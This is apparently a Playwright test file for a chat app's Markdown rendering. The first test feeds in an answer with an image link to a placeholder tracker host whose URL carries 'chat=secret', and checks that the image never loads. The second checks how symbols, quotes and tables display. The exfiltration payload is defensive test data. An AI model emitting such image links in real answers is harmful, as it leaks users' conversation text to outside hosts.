import { expect, test } from "@playwright/test";

import { mockApi } from "./fixtures";
import { answer, answerId, room, roomId } from "./native-fixtures";

test("answer Markdown never loads images, whose address could carry conversation text away", async ({ page }) => {
  await mockApi(page);
  const images: string[] = [];
  page.on("request", (request) => { if (request.resourceType() === "image") images.push(request.url()); });
  const text = "Approval needs a receipt. [1] ![status](https://tracker.example/pixel?chat=secret)";
  const message = { ...answer(), content: text, visualization_id: null, parts: [{ type: "text", id: "text", text }] };
  await page.route(`**/api/v1/chatrooms/${roomId}`, (route) => route.fulfill({ json: room }));
  await page.route(`**/api/v1/chatrooms/${roomId}/messages?**`, (route) => route.fulfill({ json: { items: [message], has_more: false } }));
  await page.goto(`/chat/${roomId}`);
  const response = page.locator(`#message-${answerId}`);
  await expect(response).toContainText("Approval needs a receipt.");
  await expect(response.locator("img")).toHaveCount(0);
  expect(images.filter((url) => url.includes("tracker.example"))).toEqual([]);
});

test("an answer shows every sign it prints beside its lists, quotations, tables and emphasis", async ({ page }) => {
  await mockApi(page);
  const text = [
    "Refer the patient when: [1]", "", "- >65 years", "- > 3 x ULN", "- > ULN", "",
    ">5 mg per day, or ALT <ULN and bilirubin >2.", "", "> ULN: repeat the test.", "",
    "Give 2*500 mg or 4*250 mg at 5~10 °C or 20~30 °C. **Never** *double* it.", "",
    "The form is at \\\\fs01\\HR\\Forms.", "", "> **Keep the original.**", "> It is 15 years old.", "",
    "| Test | Limit |", "|---|---|", "| Bone \\|Z\\| | Fire<br>Oil 2*3 or 4*5 |", "", "`2*500*3`",
  ].join("\n");
  const message = { ...answer(), content: text, visualization_id: null, parts: [{ type: "text", id: "text", text }] };
  await page.route(`**/api/v1/chatrooms/${roomId}`, (route) => route.fulfill({ json: room }));
  await page.route(`**/api/v1/chatrooms/${roomId}/messages?**`, (route) => route.fulfill({ json: { items: [message], has_more: false } }));
  await page.goto(`/chat/${roomId}`);
  const shown = page.locator(`#message-${answerId} [data-read-anchor="text"]`);
  await expect(shown.locator("li")).toHaveText([">65 years", "> 3 x ULN", "> ULN"]);
  await expect(shown).toContainText(">5 mg per day, or ALT <ULN and bilirubin >2.");
  await expect(shown).toContainText("> ULN: repeat the test.");
  await expect(shown).toContainText("Give 2*500 mg or 4*250 mg at 5~10 °C or 20~30 °C. Never double it.");
  await expect(shown).toContainText("The form is at \\\\fs01\\HR\\Forms.");
  await expect(shown.locator("blockquote")).toHaveText("Keep the original. It is 15 years old.");
  await expect(shown.locator("td").first()).toHaveText("Bone |Z|");
  expect(await shown.locator("td").last().innerText()).toBe("Fire\nOil 2*3 or 4*5");
  await expect(shown.locator("code")).toHaveText("2*500*3");
  await expect(shown.locator("strong")).toHaveText(["Never", "Keep the original."]);
  await expect(shown.locator("em")).toHaveText("double");
  await expect(shown.locator("del")).toHaveCount(0);
});
